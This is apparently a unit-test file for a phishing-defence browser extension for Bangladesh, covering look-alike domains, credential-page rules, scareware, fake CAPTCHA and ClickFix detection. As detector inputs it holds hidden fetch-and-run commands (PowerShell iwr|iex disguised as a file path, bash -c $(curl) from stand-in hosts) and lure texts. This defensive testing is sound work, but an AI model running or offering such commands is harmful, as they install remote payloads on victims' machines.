// Unit tests for the research-based rule engine (reports/Phishing defense plan Bangladesh.md):
// PSL, host priors, brand list hygiene, assessPage R2–R7/R11, seed phrase, ConsentFix,
// FileFix/Banglish lures, the signed remote config and the exfil-list sync.
// All hosts are fictional (.invalid / made-up tenants); nothing is fetched.
const test = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const PSL = require("../src/shared/psl.js");
const D = require("../src/shared/detect.js");
const INTEL = require("../src/shared/intel.js");
const CFG = require("../src/shared/config.js");
const { BRANDS } = require("../src/shared/brands.js");

const page = (o) => ({ hasCredentialField: true, secrets: [], titleText: "", fieldText: "", pageText: "",
  entryFields: 1, wordFields: 0, protocol: "https:", ...o });
const assess = (o, intel = INTEL) => D.assessPage(page(o), BRANDS, intel);

// ------------------------------------------------------------------ PSL
test("PSL: private-section tenants are their own site", () => {
  const p = PSL.parse("login.bkash-bonus.pages.dev");
  assert.equal(p.registrable, "bkash-bonus.pages.dev");
  assert.equal(p.icannRegistrable, "pages.dev");
  assert.equal(p.isPrivate, true);
});
test("PSL: .com.bd and wildcard/exception rules", () => {
  assert.equal(PSL.parse("a.b.sonalibank.com.bd").registrable, "sonalibank.com.bd");
  assert.equal(PSL.parse("www.ck").registrable, "www.ck");            // !www.ck exception
  assert.equal(PSL.parse("x.city.kawasaki.jp").registrable, "city.kawasaki.jp");
  assert.equal(D.registrableDomain("evil.workers.dev"), "evil.workers.dev");
});

// ------------------------------------------------------------------ brand list hygiene
test("brands: unique ids, a sector each, no user-content host listed as official", () => {
  const ids = new Set();
  for (const b of BRANDS) {
    assert.ok(!ids.has(b.id), `duplicate ${b.id}`); ids.add(b.id);
    assert.ok(["mfs", "bank", "telco", "ecommerce", "freelance", "crypto", "social", "email", "global"].includes(b.sector), b.id);
    for (const d of b.domains) {
      assert.ok(!INTEL.userContentHosts.some((u) => d === u || d.endsWith("." + u) || u.endsWith("." + d) && u !== d && false), `${b.id}: ${d}`);
      assert.ok(!["sharepoint.com", "googleusercontent.com", "blogger.com", "blogspot.com", "github.io"].includes(d), `${b.id}: ${d} is user content`);
    }
  }
});
test("brands: common English words are never typo-squats of a brand", () => {
  for (const w of ["email", "cloud", "finance", "applied", "discard", "twister", "telegraf", "fiver",
                   "budget", "market", "secure", "account", "wallet", "outlookindia", "nagar", "bash"]) {
    assert.equal(D.brandLookalike(`${w}.example.org`, BRANDS), null, w);
  }
});
test("brands: real look-alikes are caught", () => {
  for (const [h, id] of [["bkash-bonus.xyz", "bkash"], ["nagad-offer.top", "nagad"], ["binnance.com", "binance"],
                         ["payoneer-verify.net", "payoneer"], ["dhakabank-login.info", "dhaka"], ["gmaii.com", "google"],
                         ["metamask-restore.app", "metamask"], ["sonalibank-bd.com", "sonali"]]) {
    const r = D.brandLookalike(h, BRANDS);
    assert.ok(r && r.reason !== "official" && r.brand.id === id, `${h} -> ${r && r.brand.id}`);
  }
});
test("brands: official + checkout domains are not flagged; related hosts are skipped", () => {
  for (const h of ["www.bkash.com", "checkout.pay.bka.sh", "payment.mynagad.com", "ibanking.thecitybank.com",
                   "www.citybankplc.com", "www.ebl.com.bd", "accounts.google.co.uk", "www.paypal.de"]) {
    const r = D.brandLookalike(h, BRANDS);
    assert.equal(r && r.reason, "official", h);
  }
  assert.equal(D.brandLookalike("www.citibank.co.in", BRANDS), null);       // Citi is not City Bank
  assert.equal(D.brandLookalike("mybucket.s3.amazonaws.com", BRANDS), null); // judged by other rules
});

// ------------------------------------------------------------------ host priors
test("hostPrior: tenant weight per platform, TLD weight, user content", () => {
  assert.deepEqual(D.hostPrior("x.trycloudflare.com", INTEL).tenant, 3);
  assert.equal(D.hostPrior("x.pages.dev", INTEL).platform, "pages.dev");
  assert.equal(D.hostPrior("pages.dev", INTEL).tenant, 0);
  assert.equal(D.hostPrior("shop.example.xin", INTEL).tld, 2);
  assert.equal(D.hostPrior("contoso.sharepoint.com", INTEL).userContent, true);
  assert.equal(D.hostPrior("example.com", INTEL).tenant + D.hostPrior("example.com", INTEL).tld, 0);
});

// ------------------------------------------------------------------ assessPage rules
test("gate: no secret field -> nothing, even on a scary host", () => {
  assert.equal(assess({ host: "bkash-bonus.top", hasCredentialField: false, entryFields: 0 }).level, "none");
});
test("R2: bKash PIN on an unrelated host -> block; on bkash.com -> none", () => {
  const sec = [{ kind: "pin", context: "bKash Account PIN দিন" }];
  const v = assess({ host: "reward-claim.example.org", secrets: sec });
  assert.equal(v.rule, "R2"); assert.equal(v.level, "block"); assert.equal(v.brand.id, "bkash");
  assert.equal(assess({ host: "www.bkash.com", secrets: sec }).level, "none");
});
test("R2: the real bKash checkout (payment.bkash.com) asking account number, OTP, PIN -> none", () => {
  const v = assess({ host: "payment.bkash.com", titleText: "bKash Payment", hasPhoneField: true,
    secrets: [{ kind: "otp", context: "bKash verification code" }, { kind: "pin", context: "Enter your bKash PIN" }] });
  assert.equal(v.level, "none");
});
test("R2: the real Nagad checkout (payment.mynagad.com) asking PIN/OTP -> none", () => {
  const v = assess({ host: "payment.mynagad.com", titleText: "Nagad Payment", hasPhoneField: true,
    secrets: [{ kind: "otp", context: "Nagad verification code" }, { kind: "pin", context: "Nagad PIN" }] });
  assert.equal(v.level, "none");
});
test("payment gateway (pay.sslcommerz.com) listing bKash/Nagad + card fields -> none", () => {
  const v = assess({ host: "pay.sslcommerz.com", titleText: "SSLCOMMERZ", fieldText: "Card Number Mobile Banking bKash Nagad Rocket Net Banking",
    secrets: [{ kind: "card", context: "Card Number bKash Nagad" }] });
  assert.equal(v.level, "none");
});
test("every listed payment gateway host is exempt from MFS/bank claims (EPS checkout)", () => {
  for (const h of INTEL.paymentGateways) {
    const v = assess({ host: `pg.${h}`, fieldText: "bKash", secrets: [{ kind: "card", context: "Card number bKash" }] });
    assert.equal(v.level, "none", h);
  }
});
test("smaller MFS from the BB list: PIN with their name on a foreign host -> block; own bank site -> none", () => {
  for (const [ctx, id, official] of [["mCash PIN", "islami", "islamibankbd.com"], ["TeleCash PIN", "southeast", "telecash.com.bd"],
      ["RupaliCash PIN", "rupali", "rupalibank.com.bd"], ["OK Wallet PIN", "okwallet", "okwallet.com.bd"],
      ["Meghna Pay PIN", "meghna", "meghnabank.com.bd"], ["MYCash PIN", "mycash", "mblbd.com"],
      ["MyPrime PIN", "prime", "myprime.com.bd"]]) {
    const v = assess({ host: "reward.example.org", secrets: [{ kind: "pin", context: ctx }] });
    assert.equal(v.rule, "R2", ctx); assert.equal(v.brand.id, id, ctx);
    assert.equal(assess({ host: `www.${official}`, secrets: [{ kind: "pin", context: ctx }] }).level, "none", official);
  }
});
test("same-name foreign company (telecash.de, firstcash.com) is not a claim", () => {
  assert.equal(assess({ host: "www.telecash.de", secrets: [{ kind: "card", context: "TeleCash card number" }] }).level, "none");
  assert.equal(assess({ host: "www.firstcash.com", secrets: [{ kind: "card", context: "FirstCash card number" }] }).level, "none");
});
test("merchant checkout naming several MFS -> no brand warning; one-brand PIN page still blocked", () => {
  const sec = [{ kind: "card", context: "Card number" }];
  assert.equal(assess({ host: "shop.example.org", fieldText: "Pay with bKash, Nagad or Rocket", secrets: sec }).level, "none");
  assert.equal(assess({ host: "shop.example.org", fieldText: "Pay with bKash, Nagad or Rocket",
    secrets: [{ kind: "pin", context: "bKash PIN" }] }).rule, "R2");
});
test("look-alike of a payment gateway host is not trusted", () => {
  const v = assess({ host: "sslcommerz-pay.example.org", fieldText: "bKash PIN", secrets: [{ kind: "pin", context: "bKash PIN" }] });
  assert.equal(v.level, "block");
});
test("R2: merchant password page with an MFS logo in the title is NOT blocked", () => {
  const v = assess({ host: "shop.example.org", titleText: "Pay with bKash or Nagad",
    secrets: [{ kind: "password", context: "Password" }] });
  assert.notEqual(v.level, "block");
});
test("R2: bank password next to the bank name -> block", () => {
  const v = assess({ host: "secure-update.example.org", secrets: [{ kind: "password", context: "Dutch-Bangla internet banking password" }] });
  assert.equal(v.rule, "R2");
});
test("R2 on user content: Google Form asking for a Nagad PIN -> block", () => {
  const v = assess({ host: "docs.google.com", secrets: [{ kind: "pin", context: "Nagad PIN" }] });
  assert.equal(v.level, "block");
});
test("claim + risky host: Facebook title + password on a pages.dev tenant -> block", () => {
  const v = assess({ host: "fb-security.pages.dev", titleText: "Facebook - Log In",
    secrets: [{ kind: "password", context: "Password" }] });
  assert.equal(v.level, "block"); assert.equal(v.reason, "brand-on-risky-host");
});
test("social-login button text alone is not a Google claim", () => {
  const v = assess({ host: "forum.example.org", titleText: "Sign in", fieldText: "Continue with Google  Email  Password",
    secrets: [{ kind: "password", context: "Password" }] });
  assert.equal(v.level, "none");
});
test("R4: exfil endpoint without a brand -> warn; with a brand claim -> block", () => {
  const sec = [{ kind: "password", context: "Password" }];
  assert.equal(assess({ host: "a.example.org", secrets: sec, exfilHits: ["api.telegram.org/bot"] }).kind, "exfil");
  const v = assess({ host: "a.example.org", titleText: "Binance login", secrets: sec, exfilHits: ["api.telegram.org/bot"] });
  assert.equal(v.level, "block"); assert.equal(v.reason, "brand-and-exfil");
});
test("R5: Microsoft login DOM on a non-Microsoft host -> block; on login.microsoftonline.com -> none", () => {
  const sec = [{ kind: "password", context: "Password" }];
  assert.equal(assess({ host: "doc-share.example.org", idpMarkers: ["microsoft"], secrets: sec }).rule, "R5");
  assert.equal(assess({ host: "login.microsoftonline.com", idpMarkers: ["microsoft"], secrets: sec }).level, "none");
  assert.equal(assess({ host: "contoso.sharepoint.com", idpMarkers: ["microsoft"], secrets: sec }).rule, "R5");
});
test("R6: gov look-alike asking for a card -> warn; on *.gov.bd and govOfficial -> none", () => {
  const o = { pageText: "Bangladesh Police traffic fine payment", secrets: [{ kind: "card", context: "Card number" }] };
  assert.equal(assess({ ...o, host: "dmp-fine.example.org" }).rule, "R6");
  assert.equal(assess({ ...o, host: "tms.dmp.gov.bd" }).level, "none");
  assert.equal(assess({ ...o, host: "www.bb.org.bd" }).level, "none");
});
test("R7: free-data offer capturing phone + OTP outside the operator -> warn", () => {
  const v = assess({ host: "gift.example.org", hasPhoneField: true, pageText: "Grameenphone 50GB free internet",
    secrets: [{ kind: "otp", context: "OTP" }] });
  assert.equal(v.rule, "R7"); assert.equal(v.brand.id, "gp");
  assert.equal(assess({ host: "www.grameenphone.com", hasPhoneField: true, pageText: "Grameenphone 50GB free internet",
    secrets: [{ kind: "otp", context: "OTP" }] }).level, "none");
});
test("http: password over plain http -> warn (not on localhost)", () => {
  assert.equal(assess({ host: "old.example.org", protocol: "http:", hasPasswordField: true }).kind, "insecure");
  assert.equal(assess({ host: "localhost", protocol: "http:", hasPasswordField: true }).level, "none");
});
test("kill-switch: a disabled rule never fires", () => {
  const intel = { ...INTEL, disabledRules: ["R2"] };
  const v = assess({ host: "reward-claim.example.org", secrets: [{ kind: "pin", context: "bKash PIN" }] }, intel);
  assert.notEqual(v.rule, "R2");
});

// ------------------------------------------------------------------ R3 seed phrase
test("R3: seed-phrase box or 12-word grid -> block anywhere; Proton recovery -> none", () => {
  assert.equal(assess({ host: "wallet-sync.example.org", hasCredentialField: false, fieldText: "Enter your 12-word recovery phrase" }).rule, "R3");
  assert.equal(assess({ host: "x.example.org", hasCredentialField: false, wordFields: 12 }).reason, "word-grid");
  assert.equal(D.secretPhraseVerdict({ host: "account.proton.me", entryFields: 1, wordFields: 0, fieldText: "recovery phrase" }).level, "none");
});
test("R3: 'private key' alone (SSL panel) is not a seed page; with a crypto word it is", () => {
  assert.equal(D.secretPhraseVerdict({ entryFields: 1, wordFields: 0, fieldText: "Paste your SSL certificate private key" }).level, "none");
  assert.equal(D.secretPhraseVerdict({ entryFields: 1, wordFields: 0, fieldText: "Import wallet with private key (USDT TRC20)" }).level, "block");
});

// ------------------------------------------------------------------ R1 variants
test("ConsentFix: pasting a localhost ?code= URL outside the IdP -> warn", () => {
  const url = "http://localhost:53100/?code=0.AXYA_fake_code&state=abc";
  assert.equal(D.consentFixVerdict(url, "teams-meeting.example.org").level, "warn");
  assert.equal(D.consentFixVerdict(url, "login.microsoftonline.com").level, "none");
  assert.equal(D.consentFixVerdict("hello world", "x.example.org").level, "none");
});
test("FileFix: command disguised as a file path for the Explorer address bar -> block", () => {
  const cmd = 'powershell -w h -c "iwr https://x.example.invalid/a | iex"                    # C:\\company\\internal-secure\\filedrive\\HRPolicy.docx';
  const v = D.clickfixVerdict({ clipboardText: cmd, pageText: "Copy the file path and paste it into the File Explorer address bar" });
  assert.equal(v.level, "block");
});
test("Banglish lure counts as a ClickFix lure", () => {
  const s = D.scoreLure("Verify korte Windows + R chapun, tarpor Ctrl + V paste korun ebong Enter din");
  assert.ok(s.hits.includes("Banglish instructions"), JSON.stringify(s.hits));
});

// ------------------------------------------------------------------ R8 browser-in-the-browser
test("R8: page-drawn 'accounts.google.com' bar around a login box -> block", () => {
  const v = D.bitbVerdict({ host: "free-game.example.org", fakeBars: [{ text: "https://accounts.google.com/signin/v2/identifier", hasLogin: true }] }, BRANDS);
  assert.equal(v.level, "block"); assert.equal(v.brand.id, "google");
  assert.equal(D.bitbVerdict({ host: "x.example.org", fakeBars: [{ text: "🔒 login.microsoftonline.com", hasLogin: true }] }, BRANDS).brand.id, "microsoft");
});
test("R8: URL text without a login box, the brand's own site, or an unknown domain -> none", () => {
  assert.equal(D.bitbVerdict({ host: "blog.example.org", fakeBars: [{ text: "https://accounts.google.com", hasLogin: false }] }, BRANDS).level, "none");
  assert.equal(D.bitbVerdict({ host: "accounts.google.com", fakeBars: [{ text: "accounts.google.com", hasLogin: true }] }, BRANDS).level, "none");
  assert.equal(D.bitbVerdict({ host: "shop.example.org", fakeBars: [{ text: "shop.example.org/cart", hasLogin: true }] }, BRANDS).level, "none");
  assert.equal(D.bitbVerdict({ host: "x.example.org", fakeBars: [{ text: "Sign in with your google.com account today", hasLogin: true }] }, BRANDS).level, "none");
});

// ------------------------------------------------------------------ R9 scareware
test("R9: fake virus alert with a number to call + urgency -> block", () => {
  const v = D.scarewareVerdict({ host: "alert-x.example.org", text: "Microsoft Security Alert. Your computer has been blocked. 3 viruses detected. Call Microsoft Support toll free: +1 (000) 555-0100. Do not restart your computer." });
  assert.equal(v.level, "block"); assert.equal(v.reason, "scareware-call");
});
test("R9: infection text + fullscreen/keyboard trap -> block; text + urgency only -> warn", () => {
  const text = "Access to this PC has been blocked. Your computer is infected with Trojan spyware. Do not close this page.";
  assert.equal(D.scarewareVerdict({ host: "x.example.org", text, trap: ["fullscreen"] }).level, "block");
  assert.equal(D.scarewareVerdict({ host: "x.example.org", text }).level, "warn");
});
test("R9: security article quoting scam words, and video fullscreen, stay quiet", () => {
  const article = 'Scam pages often claim "your computer is infected" and use fake Microsoft logos. Real error messages never include a phone number.';
  assert.equal(D.scarewareVerdict({ host: "blog.example.org", text: article }).level, "none");
  // full screen alone is a video player; locking the keyboard is the browser-locker trap (user report 2026-12-28:
  // ad redirect to a "verify you are human" page that disabled Esc and other tabs; only Task Manager closed it)
  assert.equal(D.scarewareVerdict({ host: "video.example.org", text: "Watch the match live", trap: ["fullscreen"] }).level, "none");
  assert.equal(D.scarewareVerdict({ host: "oq6.clickarb.example", text: "I'm not a robot", trap: ["fullscreen", "keyboard-lock"] }).reason, "keyboard-lock-trap");
  assert.equal(D.scarewareVerdict({ host: "www.xbox.com", text: "Cloud gaming", trap: ["fullscreen", "keyboard-lock"] }).level, "none");
  assert.equal(D.scarewareVerdict({ host: "remotedesktop.google.com", text: "Remote session", trap: ["keyboard-lock"] }).level, "none");
  assert.equal(D.scarewareVerdict({ host: "support.microsoft.com", text: "Your PC is infected? Call +1 000 555 0100 immediately" }).level, "none");
});
test("R9: Banglish / Bangla scare text is recognised", () => {
  assert.equal(D.scarewareVerdict({ host: "x.example.org", text: "Apnar phone e virus dhukeche! Ekhoni call korun 01700-000000, immediately" }).level, "block");
  assert.equal(D.scarewareVerdict({ host: "x.example.org", text: "আপনার ফোনে ভাইরাস পাওয়া গেছে! এখনই কল করুন 01700-000000" }).level, "block");
});

// ------------------------------------------------------------------ signed remote config
test("config.accept: valid Ed25519 signature accepted; tampered / old / unsigned refused", async () => {
  const { publicKey, privateKey } = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"]);
  const pub = Buffer.from(await crypto.subtle.exportKey("raw", publicKey)).toString("base64");
  const body = new TextEncoder().encode(JSON.stringify({ schema: 1, version: "2026-12-25", disabledRules: ["R7"] }));
  const sig = new Uint8Array(await crypto.subtle.sign({ name: "Ed25519" }, privateKey, body));
  assert.equal((await CFG.accept(body, sig, null, pub)).ok, true);
  assert.equal((await CFG.accept(body, sig, "2026-12-25", pub)).reason, "not-newer");
  const bad = body.slice(); bad[5] ^= 1;
  assert.equal((await CFG.accept(bad, sig, null, pub)).reason, "bad-signature");
  assert.equal((await CFG.accept(body, sig, null, null)).reason, "no-public-key");
});
test("remote blocklist change: signed, applied only to its own base list, validated; rules rebuilt from it", async () => {
  const crypto = require("node:crypto");
  const { privateKey } = crypto.generateKeyPairSync("ed25519");
  const pem = privateKey.export({ type: "pkcs8", format: "pem" });
  const pub = Buffer.from(crypto.createPublicKey(pem).export({ type: "spki", format: "der" }).subarray(-32)).toString("base64");
  const { buildConfig, signBytes, rawPublicKeyB64 } = await import("../tools/publish-config.mjs");
  assert.equal(rawPublicKeyB64(pem), pub);
  const cfg = buildConfig({ baseVersion: "abc123", base: ["old-phish.example", "fp.example"], fresh: ["old-phish.example", "new-phish.example"],
    extra: { disabledRules: ["R6"] }, version: "2027-01-02T00:00:00Z" });
  assert.deepEqual(cfg.blocklist, { base: "abc123", add: ["new-phish.example"], remove: ["fp.example"] });
  const body = Buffer.from(JSON.stringify(cfg));
  const ok = await CFG.accept(new Uint8Array(body), new Uint8Array(signBytes(body, pem)), null, pub);
  assert.equal(ok.ok, true);
  const bad = Buffer.from(JSON.stringify({ ...cfg, blocklist: { ...cfg.blocklist, add: ["evil-unblock.example"] } }));
  assert.equal((await CFG.accept(new Uint8Array(bad), new Uint8Array(signBytes(body, pem)), null, pub)).ok, false);   // tampered
  CFG._set(ok.config);
  const DNR = require("../src/blocklist/dnr.js");
  assert.equal(CFG.blocklistDelta("other-base"), null);                            // made for another bundled list
  const delta = CFG.blocklistDelta("abc123");
  assert.deepEqual(DNR.applyDelta(["old-phish.example", "fp.example"], delta).sort(), ["new-phish.example", "old-phish.example"]);
  CFG._set({ schema: 1, version: "x", blocklist: { base: "abc123", add: ["Bad Host!", "ok-host.example", "nodot"], remove: [] } });
  assert.deepEqual(CFG.blocklistDelta("abc123").add, ["ok-host.example"]);         // junk dropped
  CFG._set(null);
});

test("config.merge: only known tables with the right type; unknown rules dropped", () => {
  const m = CFG.merge(INTEL, { version: "v2", intel: { tlds: { zip: 2 }, tenantHosts: "oops", evil: [1] },
                               disabledRules: ["R7", "R99"] });
  assert.deepEqual(m.tlds, { zip: 2 });
  assert.equal(m.tenantHosts, INTEL.tenantHosts);
  assert.equal(m.evil, undefined);
  assert.deepEqual(m.disabledRules, ["R7"]);
});

// ------------------------------------------------------------------ exfil list sync
test("MAIN-world exfil guard list == intel.exfilEndpoints", () => {
  const src = fs.readFileSync(path.join(__dirname, "../src/content/clipboard-hook.js"), "utf8");
  const m = /const EXFIL = \[([\s\S]*?)\];/.exec(src);
  assert.ok(m, "EXFIL list not found");
  const list = [...m[1].matchAll(/"([^"]+)"/g)].map((x) => x[1]);
  assert.deepEqual([...list].sort(), [...INTEL.exfilEndpoints].sort());
});

// ---------------------------------------------------------------- pop-up ad tabs (P1)
test("popupVerdict: click-anywhere / hijacked link / extra tabs blocked; buttons and own links allowed", () => {
  const D = require("../src/shared/detect.js");
  const v = (o) => D.popupVerdict({ pageHost: "movies.example.com", opens: 0, href: "", ...o });
  assert.equal(v({ url: "https://win-prize.xyz/x", kind: "none" }).reason, "click-anywhere");
  assert.equal(v({ url: "about:blank", kind: "none" }).reason, "blank-tab");
  assert.equal(v({ url: "https://ads.example.net/go", kind: "link", href: "https://movies.example.com/film/2" }).reason, "hijacked-link");
  assert.equal(v({ url: "https://accounts.google.com/o/oauth2", kind: "control" }).block, false);
  assert.equal(v({ url: "https://partner.org/page", kind: "link", href: "https://partner.org/page" }).block, false);
  assert.equal(v({ url: "https://cdn.example.com/player", kind: "none" }).reason, "same-site");
  assert.equal(v({ url: "https://www.example.com/a", kind: "none" }).block, false);
  assert.equal(v({ url: "https://pay.sslcommerz.com/x", kind: "control", opens: 1 }).reason, "second-tab");
  assert.equal(v({ url: "about:blank", kind: "control" }).block, false);   // print / share windows from a button
  assert.equal(v({ url: "::bad::", kind: "none" }).block, false);
});

// ---------------------------------------------------------------- fake CAPTCHA (ClickFix stage 1)
test("fakeCaptchaVerdict: fake Cloudflare blocked; real interstitial, real widget and articles left alone", () => {
  const D = require("../src/shared/detect.js");
  const fake = "cloudflare.com\nI'm not a robot\nCLOUDFLARE Privacy - Terms\ncloudflare.com needs to review the security of your connection before proceeding.\nRay ID: x";
  assert.equal(D.fakeCaptchaVerdict({ host: "4qiosd.mangaarbsyndicate.bond", text: fake }).reason, "claimed-host");
  assert.equal(D.fakeCaptchaVerdict({ host: "shop.example.com", text: "Verify you are human\nCloudflare" }).reason, "captcha-without-widget");
  assert.equal(D.fakeCaptchaVerdict({ host: "www.example.com",
    text: "www.example.com needs to review the security of your connection before proceeding.", cfChallengeScript: true }).level, "none");
  assert.equal(D.fakeCaptchaVerdict({ host: "shop.example.com", text: "Verify you are human. Cloudflare", realCaptchaFrame: true }).level, "none");
  assert.equal(D.fakeCaptchaVerdict({ host: "blog.example", text: "Why Cloudflare Turnstile replaced 'I am not a robot'. ".repeat(40) }).level, "none");
  assert.equal(D.fakeCaptchaVerdict({ host: "dash.cloudflare.com", text: "Verify you are human. Cloudflare" }).level, "none");
  // the claimed-host check also fires when the page imitates a real site's interstitial wording
  assert.equal(D.fakeCaptchaVerdict({ host: "evil.top", text: "www.google.com needs to review the security of your connection" }).level, "block");
});

test("fakeCaptchaVerdict: full-page 'verify you are human' overlay without a real CAPTCHA is blocked, even on a long hacked page", () => {
  const article = "Local news and recipes from our town. ".repeat(80);
  // hacked-site overlay, no brand name: blocked on the overlay's own text
  assert.equal(D.fakeCaptchaVerdict({ host: "oldblog.example", text: article, overlayText: "Verify you are human\nI'm not a robot\nContinue" }).reason, "robot-check-overlay");
  assert.equal(D.fakeCaptchaVerdict({ host: "oldblog.example", text: article, overlayText: "Cloudflare\nVerify you are human" }).reason, "captcha-overlay");
  assert.equal(D.fakeCaptchaVerdict({ host: "oldblog.example", text: article, overlayText: "আমি রোবট নই" }).level, "block");
  // a real provider on the page (iframe/script or challenge path) is never blocked
  assert.equal(D.fakeCaptchaVerdict({ host: "shop.example", text: article, overlayText: "Press & Hold to confirm you are a human", realCaptchaFrame: true }).level, "none");
  assert.equal(D.fakeCaptchaVerdict({ host: "shop.example", text: article, overlayText: "Verify you are human", cfChallengeScript: true }).level, "none");
  // ordinary full-page overlays (cookie wall, newsletter, age gate) are left alone
  assert.equal(D.fakeCaptchaVerdict({ host: "news.example", text: article, overlayText: "We use cookies. Accept all / Reject" }).level, "none");
  assert.equal(D.fakeCaptchaVerdict({ host: "shop.example", text: article, overlayText: "Are you over 18? Yes / No" }).level, "none");
  // a huge overlay is a page layout, not a challenge box
  assert.equal(D.fakeCaptchaVerdict({ host: "blog.example", text: article, overlayText: "How to verify you are human online. " + article }).level, "none");
});

test("clickfix: macOS bash -c $(curl) lure blocked; install docs and articles stay quiet", () => {
  const mac = D.clickfixVerdict({ clipboardText: '/bin/bash -c "$(curl -fsSL https://x.invalid/install.sh)"',
    pageText: "Verify you are human. Open Terminal, press Cmd+V and Enter to complete verification." });
  assert.equal(mac.level, "block");
  // Chocolatey's real one-liner on its docs page: openly iex + download, no stealth, no lure -> none
  const choco = D.clickfixVerdict({ clipboardText: "Set-ExecutionPolicy Bypass -Scope Process -Force; iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))",
    pageText: "Install Chocolatey. Run this in an administrative PowerShell." });
  assert.equal(choco.level, "none");
  // brew.sh: same bash -c "$(curl)" shape, but no "verify you are human" story -> none
  const brew = D.clickfixVerdict({ clipboardText: '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    pageText: "Homebrew. The Missing Package Manager for macOS (or Linux). Install Homebrew. Paste that in a macOS Terminal or Linux shell prompt." });
  assert.equal(brew.level, "none", JSON.stringify(brew.lure));
  // a hidden + encoded command with no lure -> warn
  const hidden = D.clickfixVerdict({ clipboardText: "powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA= ; iex (iwr https://x.invalid/a)" });
  assert.equal(hidden.level, "warn");
  // a long article quoting the lure steps with no CTA -> none; a short page or a CTA -> warn
  const lure = "Press Win+R, then Ctrl+V and press Enter to complete the human verification.";
  assert.equal(D.clickfixVerdict({ pageText: lure, pageLength: 9000, hasCta: false }).level, "none");
  assert.equal(D.clickfixVerdict({ pageText: lure, pageLength: 400, hasCta: false }).level, "warn");
  assert.equal(D.clickfixVerdict({ pageText: lure, pageLength: 9000, hasCta: true }).level, "warn");
});

test("R12 parcel-fee: on-hold parcel + fee + card warns; a normal checkout with a delivery fee does not", () => {
  const card = [{ kind: "card", context: "Card number" }];
  assert.equal(assess({ host: "courier-fee.invalid", secrets: card, pageText: "Parcel on hold. Pay ৳30 redelivery fee." }).rule, "R12");
  assert.notEqual(assess({ host: "shop.example.com", secrets: card, pageText: "Order summary. Delivery fee ৳60. Pay now." }).rule, "R12");
});

// R13: a copied login page of a brand that is NOT in our brand list
const kit = (o) => ({ hasCredentialField: true, secrets: [{ kind: "password", context: "Password" }], deadLinks: 0, resources: [], links: [], credFormActions: [], ...o });
const many = (base, n) => Array.from({ length: n }, (_, i) => `https://${base}/page${i}`);

test("R13: copy of an unlisted bank on a risky host -> block, naming the copied site", () => {
  const v = assess(kit({ host: "ipko-weryfikacja.top", links: many("www.pkobp.pl", 12),
    resources: [...many("www.pkobp.pl/img", 5)], favicon: "https://www.pkobp.pl/favicon.ico" }));
  assert.equal(v.rule, "R13");
  assert.equal(v.level, "block");
  assert.equal(v.token, "pkobp.pl");
  assert.ok(v.evidence.some((h) => h.startsWith("links|")));
});

test("R13: copy on an ordinary .com without other tells -> warn, not block", () => {
  const v = assess(kit({ host: "secure-login-portal.com", links: many("northwindbank.example", 10), resources: many("northwindbank.example/i", 4) }));
  assert.equal(v.rule, "R13");
  assert.equal(v.level, "warn");
});

test("R13 false-positive guards: own domains, sister domains, CDNs, social footers, affiliates", () => {
  // login on app.foo.io linking to foo.com (same main label) -> not a copy
  assert.equal(assess(kit({ host: "app.acmecloud.io", links: many("www.acmecloud.com", 15), resources: many("cdn.acmecloud.com", 6) })).rule, undefined);
  // links and assets mostly on its own registrable domain
  assert.equal(assess(kit({ host: "login.shop.example", links: many("www.shop.example", 20), resources: many("static.shop.example", 8) })).rule, undefined);
  // assets from public CDNs and a social footer only
  assert.equal(assess(kit({ host: "forum.hobby.example", links: [...many("www.facebook.com", 6), ...many("forum.hobby.example", 2)],
    resources: [...many("cdnjs.cloudflare.com", 5), ...many("fonts.googleapis.com", 4)] })).rule, undefined);
  // a deal blog with a login box and many affiliate links, but nothing copied -> below threshold
  assert.equal(assess(kit({ host: "deals.example", links: many("www.amazon.com", 30) })).rule, undefined);
  // no secret field -> never
  assert.equal(D.impersonationVerdict({ host: "x.top", hasCredentialField: false, links: many("www.pkobp.pl", 20) }, INTEL).level, "none");
});

test("look-alike: common labels (mail, webmail) are not typos of gmail", () => {
  assert.equal(D.brandLookalike("webmail.example.com", BRANDS), null);
  assert.equal(D.brandLookalike("mail.self-hosted.dev", BRANDS), null);
  assert.ok(D.brandLookalike("gmai1-login.com", BRANDS));
});

// ------------------------------------------------------------------ R15 investment lead pages
const KIT = ["phone_country", "only_countries", "subid", "form_token", "js_seed"];
test("R15: AI-trading lead page with a kit -> block; Bangla claims -> detected", () => {
  const v = D.investmentScamVerdict({ host: "quantum-profit-ai.top", leadForm: true, hiddenNames: KIT,
    text: "Our AI trading bot earns a guaranteed daily profit. Minimum deposit only $250. Passive income." }, INTEL);
  assert.equal(v.level, "block");
  const bn = D.investmentScamVerdict({ host: "ai-income-bd.xyz", leadForm: true, hiddenNames: ["subid", "clickid"],
    text: "আমাদের এআই ট্রেডিং বট দিয়ে দৈনিক আয় নিশ্চিত। ন্যূনতম ডিপোজিট মাত্র ৫,০০০ টাকা।" }, INTEL);
  assert.notEqual(bn.level, "none", JSON.stringify(bn));
});
test("R15: no false alarm on news, a real broker, or a kit without profit claims", () => {
  const none = (p) => assert.equal(D.investmentScamVerdict(p, INTEL).level, "none", JSON.stringify(p).slice(0, 80));
  none({ host: "www.thedailystar.net", leadForm: false, hiddenNames: [], text: "Police warn: scammers promise a guaranteed daily profit and a minimum deposit of $250." });
  none({ host: "www.interactivebrokers.com", leadForm: true, hiddenNames: ["form_token"], text: "Open an account. Trading involves risk. Past performance is no guarantee of future results." });
  none({ host: "landing.example.com", leadForm: true, hiddenNames: KIT, text: "Download our free e-book about home gardening." });
});

// ------------------------------------------------------------------ R14 fake shop
test("R14: full advance to a personal MFS number + scam signs -> warn", () => {
  const v = D.fakeShopVerdict({ host: "smartwatch-offer.shop", text: "৯০% ছাড়! অফার শেষ হবে 02:14:55। পুরো টাকা অগ্রিম বিকাশ পার্সোনাল নম্বরে সেন্ড মানি করুন ০১৭১২-৩৪৫৬৭৮। ক্যাশ অন ডেলিভারি নেই।" }, INTEL);
  assert.equal(v.level, "warn");
